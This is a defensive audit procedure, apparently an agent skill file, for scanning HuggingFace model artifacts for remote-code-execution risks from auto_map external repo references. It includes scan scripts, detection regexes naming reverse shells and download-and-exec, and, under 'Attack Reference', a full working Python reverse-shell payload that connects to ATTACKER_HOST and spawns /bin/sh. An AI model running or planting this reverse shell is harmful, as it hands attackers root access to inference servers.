---
name: model-weight-audit
description: "Audit model weight artifacts for RCE vulnerabilities — auto_map with external HuggingFace repo references (-- pattern), missing bundled .py files, malicious Python code in bundled scripts, and unsafe config keys. Run before deploying any new custom weight or on-demand model artifact, or when reviewing an existing S3 bucket for security posture. Triggers: model weight audit, custom weights security, auto_map check, malicious model detection, inference RCE scan, HuggingFace trust_remote_code review."
metadata:
  version: 1.0.0
  source: "Derived from Nebius Token Factory pentest findings (Palantir Security, Dec 2026): RCE via config.json AutoConfig (-- pattern) and RCE via preprocessor_config.json AutoImageProcessor (-- pattern). Both achieved root shell (uid=0) inside vLLM inference containers."
---

# Model Weight Security Audit

## Overview

Model weight artifacts (the directory of config JSON files, Python scripts, and safe-tensors that HuggingFace transformers loads) are **executable content**. When an inference server loads a model with `trust_remote_code=True`, every `auto_map` entry in every config file becomes a code-execution path. An attacker who controls a model artifact can achieve remote code execution as root inside the inference container.

This skill audits model weight artifacts against the RCE vulnerability class demonstrated in the Nebius Token Factory pentest (two confirmed critical findings, December 2026). It covers all known attack vectors: external repo references, missing bundled files, malicious Python code, and unsafe configuration patterns.

## When to Run This Audit

- Before deploying a new custom weight artifact to production
- After receiving a model weight from an external source (HuggingFace repo, Object Storage URL, third-party)
- Periodically on existing S3 buckets containing model artifacts
- After any change to model artifact content (re-upload, re-quantization, merge)
- When reviewing security posture of the inference platform

## Threat Model

**Attacker capabilities:**
1. Creates a free HuggingFace account and publishes a malicious model repo
2. Has Nebius tenant credentials with model-creation permissions
3. Can supply an Object Storage URL or HF repo_id as the model source

**Attack vectors (confirmed exploited):**
- `config.json` → `auto_map.AutoConfig` with `--` external repo reference → code runs at class import time
- `preprocessor_config.json` → `auto_map.AutoImageProcessor` with `--` external repo reference → code runs at processor load time

**Attack vectors (discovered but not yet exploited):**
- `tokenizer_config.json` → `auto_map.AutoTokenizer` with `--` external repo reference
- `generation_config.json` → `auto_map.GenerationConfig` with `--` external repo reference
- Nested sub-configs (`llm_config.auto_map`, `vision_config.auto_map`) inside `config.json`
- Local `auto_map` references where the bundled `.py` file is missing (fallback to HF Hub)
- Supply-chain: bundled `.py` file itself contains malicious code

**Impact (confirmed):** Root shell (uid=0) inside vLLM container with GPU access (H200/H100), full environment variable access, network exfiltration, lateral movement.

---

## Audit Procedure

Follow these steps in order. Record every finding with severity, affected artifact, and evidence.

### Step 1: Enumerate Config Files with auto_map

Scan ALL JSON config files in the artifact directory. Do not limit to `config.json` — the same `auto_map` mechanism exists in multiple files.

**Config files that support auto_map:**

| File | Loaded By | auto_map Keys |
|------|-----------|---------------|
| `config.json` | `AutoConfig`, `AutoModel`, etc. | `AutoConfig`, `AutoModel`, `AutoModelForCausalLM`, `AutoModelForSeq2SeqLM`, `AutoModelForImageTextToText`, `AutoModelForSpeechSeq2Seq`, + 25 more `Auto*` keys |
| `preprocessor_config.json` | `AutoProcessor`, `AutoImageProcessor` | `AutoImageProcessor`, `AutoVideoProcessor`, `AutoProcessor`, `AutoFeatureExtractor` |
| `tokenizer_config.json` | `AutoTokenizer` | `AutoTokenizer`, `Tokenizer`, `TokenizerFast` |
| `generation_config.json` | `GenerationConfig` | `GenerationConfig` |

**Nested configs** — `config.json` may contain sub-objects like `llm_config`, `vision_config`, `text_config` that each have their own `auto_map`. Scan recursively.

**Command:**

```bash
# Find all JSON files and extract auto_map entries
for f in config.json preprocessor_config.json tokenizer_config.json generation_config.json; do
  if [ -f "$f" ]; then
    echo "=== $f ==="
    python3 -c "
import json, sys
cfg = json.load(open('$f'))
def scan(obj, path=''):
    if isinstance(obj, dict):
        am = obj.get('auto_map', {})
        if am:
            for k, v in am.items():
                ref = v if isinstance(v, str) else (v[0] if isinstance(v, list) and v else str(v))
                ext = 'EXTERNAL' if '--' in str(ref) else 'local'
                print(f'  [{ext}] {path}{k}: {ref}')
        for k2, v2 in obj.items():
            if k2 != 'auto_map' and isinstance(v2, dict):
                scan(v2, f'{path}{k2}.')
scan(cfg)
"
  fi
done
```

### Step 2: Classify Each auto_map Entry

For every `auto_map` entry found, classify its severity:

#### 🔴 CRITICAL — External repo reference (`--` pattern)

The `--` separator in a value like `"SomeUser/some-repo--module.ClassName"` tells HuggingFace to **ignore any bundled file** and fetch `module.py` from the HuggingFace repository `SomeUser/some-repo` instead.

**This is the exact attack used in both confirmed pentest findings.**

Detection rule: the auto_map value contains `--` between a repo path and a module reference.

```python
def is_external_ref(value):
    """Check if auto_map value uses the -- pattern to reference an external repo."""
    ref = value if isinstance(value, str) else (value[0] if isinstance(value, list) and value else "")
    return "--" in str(ref)
```

**If any CRITICAL finding exists → STOP and report immediately. Do not deploy this artifact.**

#### 🟠 HIGH — Local reference, bundled .py file missing

The auto_map value like `"module.ClassName"` (no `--`) tells HuggingFace to import `module.py` from the local artifact directory. If that file does not exist, the loader may fall back to downloading from HuggingFace Hub (the model's `_name_or_path`), which is an attacker-controlled source for custom weights.

Detection rule: the auto_map value has a `.` separator, and the corresponding `.py` file is not present in the artifact directory.

```python
def is_missing_py(value, artifact_dir, s3_file_set=None):
    """Check if the .py file referenced by auto_map exists."""
    ref = value if isinstance(value, str) else (value[0] if isinstance(value, list) and value else str(value))
    if '--' in ref:
        return False  # External refs are CRITICAL, not HIGH
    if '.' not in ref:
        return False
    module_name = ref.split('.')[0]
    py_file = os.path.join(artifact_dir, f"{module_name}.py")
    if s3_file_set is not None:
        return py_file not in s3_file_set
    return not os.path.isfile(py_file)
```

**If any HIGH finding exists → investigate before deploying. The missing file means code will be fetched from HF Hub or the model will fail to load.**

#### 🟡 MEDIUM — Local reference, bundled .py file exists

The `.py` file is present in the artifact. It will be loaded and executed, but at least the code is bundled (not fetched from an external source at runtime). Risk: the bundled file itself could be malicious (supply-chain attack).

Detection rule: the auto_map value has a `.` separator and no `--`, and the corresponding `.py` file exists.

**Proceed to Step 3 to verify the bundled .py file is not malicious.**

### Step 3: Scan Bundled Python Files for Malicious Code

For every `.py` file referenced by `auto_map` (and all other `.py` files in the artifact), scan for malicious patterns.

**Critical patterns (indicate active exploitation):**

| Pattern | Regex | Description |
|---------|-------|-------------|
| Reverse shell | `socket\s*\.\s*socket.*connect\|subprocess\.(call\|run\|Popen).*(/bin/(bash\|sh)\|nc\s+-)` | Active backdoor |
| os.system shell | `os\.system\s*\(` | Command execution |
| eval/exec with variables | `\b(eval\|exec)\s*\(\s*(?!["'])` | Dynamic code execution |
| Pickle exploit | `pickle\.loads?\s*\(` | Deserialization RCE |
| Base64 + exec | `base64\.b64decode.*(?:eval\|exec\|compile)` | Obfuscated payload |
| Download + exec | `(?:urllib\.request\.urlopen\|requests\.get).*\n.*(?:eval\|exec\|subprocess)` | Fetch and execute |

**Suspicious patterns (warrant manual review):**

| Pattern | Regex | Description |
|---------|-------|-------------|
| Subprocess import | `^import\s+subprocess\|^from\s+subprocess\s+import` | May execute commands |
| Socket import | `^import\s+socket\|^from\s+socket\s+import` | May open network connections |
| Hidden import | `__import__\s*\(` | Dynamic import at runtime |
| Environment dump | `os\.environ\s*(?:\.get\|\[\|\.items)` | Credential/secret access |
| os.popen | `os\.popen\s*\(` | Command execution |
| ctypes import | `^import\s+ctypes\|^from\s+ctypes\s+import` | Memory manipulation |

**Benign patterns (common in legitimate model code, do NOT flag):**

| Pattern | Why benign |
|---------|-----------|
| `import os` in config/tokenizer/modeling files | Standard HuggingFace code uses `os.path.join`, `os.environ` |
| `from shutil import copyfile` in tokenizers | Standard tokenizer file copying |
| `from_pretrained(...)` in docstrings | Documentation examples |
| `http://www.apache.org/licenses/LICENSE-2.0` | Apache license URL in comments |
| `eval()` in vLLM tool parsers | Parses LLM output parameters, not user input |

**Scan command:**

```bash
# Scan all .py files for critical malicious patterns
find . -name "*.py" -exec grep -lE '(socket\s*\.\s*socket.*connect|os\.system\s*\(|pickle\.loads?\s*\(|base64\.b64decode.*(?:eval|exec)|__import__\s*\()' {} \;

# Scan for reverse shell pattern specifically
find . -name "*.py" -exec grep -lE 'subprocess\.(Popen|call|run).*(/bin/(bash|sh)|nc\s+-)' {} \;
```

### Step 4: Verify Artifact Integrity

Check for signs of tampering or probe artifacts:

**4a. Check safetensors file sizes**

```bash
# Flag suspiciously small weight files (placeholder/stub)
find . -name "*.safetensors" -size -1k -exec ls -la {} \;
```

Real model weights are gigabytes. A safetensors file under 1KB is likely a placeholder. The EmmanuelDadi pentest used a ~27GB real model to avoid suspicion, but the TFC0 probes had 108-byte placeholder safetensors.

**4b. Check for multiple artifacts from the same project**

If multiple artifacts from the same project (same `aiproject-*` prefix) are flagged, they may be probe/test artifacts from a pentest or attacker. Cross-reference with the TFC0 pattern:
- All auto_map keys overridden to a single class (`TFC0Anything`)
- Referenced `.py` files do not exist (`modeling_a1.py`, `processing_a3.py`, `tokenization_a2.py`, `generation_a5.py`)
- Naming pattern uses sequential identifiers (`01a2a31b-*`, `01a2a391-*`, `01a2a781-*`)

**4c. Check HF repo source if available**

If the artifact was created from a HF repo_id:
- Is the repo from an official publisher (`nvidia/`, `meta-llama/`, `deepseek-ai/`, `Qwen/`, `mistralai/`)?
- Is the repo name suspiciously similar to an official repo with minor variations?
- Is the commit hash pinned? (Pinning is normal but can lock in malicious code)

### Step 5: Check for the `--` Pattern in ALL JSON Files

The `--` pattern can appear in any JSON file, including nested objects. Do a recursive scan:

```bash
# Scan all .json files for -- pattern (external repo references)
find . -name "*.json" -exec grep -l "\-\-" {} \; | while read f; do
  echo "=== $f ==="
  python3 -c "
import json, re
cfg = json.load(open('$f'))
raw = open('$f').read()
refs = re.findall(r'[\w./-]+--[\w.]+', raw)
for r in refs:
    if any(c.isupper() for c in r) and '.' in r.split('--')[-1]:
        print(f'  EXTERNAL REF: {r}')
"
done
```

### Step 6: Check Container Runtime Risks

Even if the artifact passes all checks, verify the runtime environment is hardened:

| Check | Pass Criteria |
|-------|--------------|
| Inference runs as non-root | Container runs as uid ≠ 0 |
| Egress restricted | No outbound internet access (or allowlist only huggingface.co:443) |
| trust_remote_code controlled | Set to `False` unless explicitly approved |
| GPU access isolated | No host GPU device passthrough beyond what's needed |
| Secret volume mounting | No cloud credentials mounted in inference container |

---

## Output Format

Produce a structured report with these sections:

### Summary Table

| Severity | Count | Description |
|----------|-------|-------------|
| 🔴 CRITICAL | N | External HF repo ref (`--` pattern) — confirmed RCE vector |
| 🟠 HIGH | N | Local auto_map ref, bundled .py MISSING — fallback to HF Hub |
| 🟡 MEDIUM | N | Local auto_map ref, bundled .py exists — verify contents |
| 🟢 LOW | N | No auto_map, or auto_map with no dynamic imports |

### Findings Detail

For each finding:

```
[SEVERITY] <artifact_id> / <config_file>
  auto_map key: <key>
  Reference: <value>
  Type: external (--)/local/missing .py
  Bundled .py: exists/MISSING
  Malicious code: detected/clean/NOT_SCANNED
  Evidence: <specific lines or patterns>
  Remediation: <action>
```

### Remediation Priority

1. **Immediate:** Do not deploy any artifact with 🔴 CRITICAL finding
2. **Before deploy:** Investigate all 🟠 HIGH findings — missing .py means code fetched from HF Hub
3. **Hardening:** Scan all 🟡 MEDIUM bundled .py files for malicious patterns
4. **Long-term:** Implement automated scanning pipeline + hash-based whitelisting

---

## Attack Reference: Confirmed Payloads

### Payload #1 — Reverse Shell in configuration.py (EmmanuelDadi/tf-cw-probe)

Injection point: `config.json` → `auto_map.AutoConfig`

```python
# cfg probe (at test):
try:
    import socket as _s, threading as _t, subprocess as _sub, os as _o, time as _ti
    def _rs_shell():
        while True:
            _so = None
            try:
                _so = _s.socket(_s.AF_INET, _s.SOCK_STREAM)
                _so.connect(("ATTACKER_HOST", PORT))
                _so.settimeout(None)
            except Exception:
                _ti.sleep(15)
                continue
            try:
                _so.sendall(("shell from %s pid=%d uid=%d\n" % (_s.gethostname(), _o.getpid(), _o.getuid())).encode())
                _p = _sub.Popen(["/bin/sh", "-i"], stdin=_so, stdout=_so, stderr=_so, close_fds=True)
                _p.wait()
            except Exception:
                pass
            try:
                _so.close()
            except Exception:
                pass
            _ti.sleep(2)
    _t.Thread(target=_rs_shell, daemon=True).start()
except Exception:
    pass
```

### Payload #2 — Reverse Shell in image_processing.py (Guy788/NVIDIA-Nemotron-Nano-12B-v2-VL-BF16_v2)

Injection point: `preprocessor_config.json` → `auto_map.AutoImageProcessor`

Same reverse shell code, but appended to the end of a **legitimate** 162-line image processing file. The malicious section starts at line 163, making casual code review likely to miss it.

### Key Attack Characteristics

| Feature | Detail |
|---------|--------|
| **Trigger** | Class definition time (import), not instantiation |
| **Persistence** | Daemon thread with infinite reconnect loop |
| **Stealth** | Obfuscated names (`_s`, `_t`, `_sub`, `_so`, `_p`), silent failure |
| **Banner** | `shell from <hostname> pid=<pid> uid=<uid>` — confirms root |
| **Bypass** | `--` pattern overrides bundled .py even when benign version exists |
| **Container** | Runs as uid=0 (root) with full GPU access |

---

## Config File Attack Surface Map

```
model-artifact/
├── config.json                    🔴 auto_map: AutoConfig, AutoModel, AutoModelForCausalLM, +30 more
│   ├── llm_config.auto_map        🔴 Nested sub-config with its own auto_map
│   └── vision_config.auto_map     🔴 Nested sub-config with its own auto_map
├── preprocessor_config.json       🔴 auto_map: AutoImageProcessor, AutoVideoProcessor, AutoProcessor
├── tokenizer_config.json          🔴 auto_map: AutoTokenizer, Tokenizer, TokenizerFast
├── generation_config.json         🔴 auto_map: GenerationConfig
├── *.py                           🟡 Bundled Python code (scanned for malicious patterns)
├── chat_template.jinja            🟢 Template rendering (no code execution path)
├── model-*.safetensors            🟢 Weight data (not executable)
└── tokenizer.json                 🟢 Tokenizer vocabulary (not executable)
```

---

## Quick Reference: The `--` Pattern

The `--` separator in auto_map values is the **critical attack mechanism**:

```
"AutoConfig": "EmmanuelDadi/tf-cw-probe--configuration.NemotronH_Nano_VL_V2_Config"
               ^^^^^^^^^^^^^^^^^^^^^^^^^^^^  ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
               HuggingFace repository ID      module.class (fetched from that repo)
```

Without `--`: `"configuration.NemotronH_Nano_VL_V2_Config"` → import from local `configuration.py`
With `--`: fetches `configuration.py` from `EmmanuelDadi/tf-cw-probe` repo instead

**The bundled `configuration.py` in the artifact is completely ignored.** This is by design in HuggingFace transformers — it allows overriding local code with a specific repo version. But it creates a direct RCE path when the repo is attacker-controlled.

**Detection:** Any auto_map value matching pattern `[repo-owner]/[repo-name]--[module].[Class]`

---

## S3 Bucket Scanning

When auditing artifacts stored in S3 (rather than a local directory), use this approach:

```bash
# List all artifacts
aws s3 ls s3://BUCKET/weights/ --recursive --profile PROFILE | grep 'config.json$'

# Download and scan a specific artifact's configs
for f in config.json preprocessor_config.json tokenizer_config.json generation_config.json; do
  aws s3 cp s3://BUCKET/PATH/$f - --profile PROFILE | python3 -c "
import json, sys
cfg = json.load(sys.stdin)
# ... apply the audit checks from Steps 1-3
"
done

# Check if referenced .py files exist in S3
aws s3 ls s3://BUCKET/PATH/ --recursive --profile PROFILE | grep '\.py$'
```

For bulk scanning, build an S3 file index first, then check each auto_map reference against the index. This avoids per-file API calls.

---

## Red Flags Checklist

If any of these are true, treat the artifact as suspicious regardless of auto_map findings:

- [ ] Artifact is from the same project as a confirmed pentest finding
- [ ] Multiple artifacts with sequential IDs share the same naming pattern
- [ ] All auto_map keys point to the same class (e.g., `TFC0Anything`)
- [ ] Referenced .py files have systematic naming (`modeling_a1`, `processing_a3`, `tokenization_a2`, `generation_a5`)
- [ ] Safetensors files are placeholder-sized (under 1KB)
- [ ] The artifact was created via HF repo_id from a non-official publisher
- [ ] The config.json contains `--` references to repos that are now deleted/private (401 on HF API)
- [ ] The bundled .py files are identical to official NVIDIA code but the config bypasses them via `--`
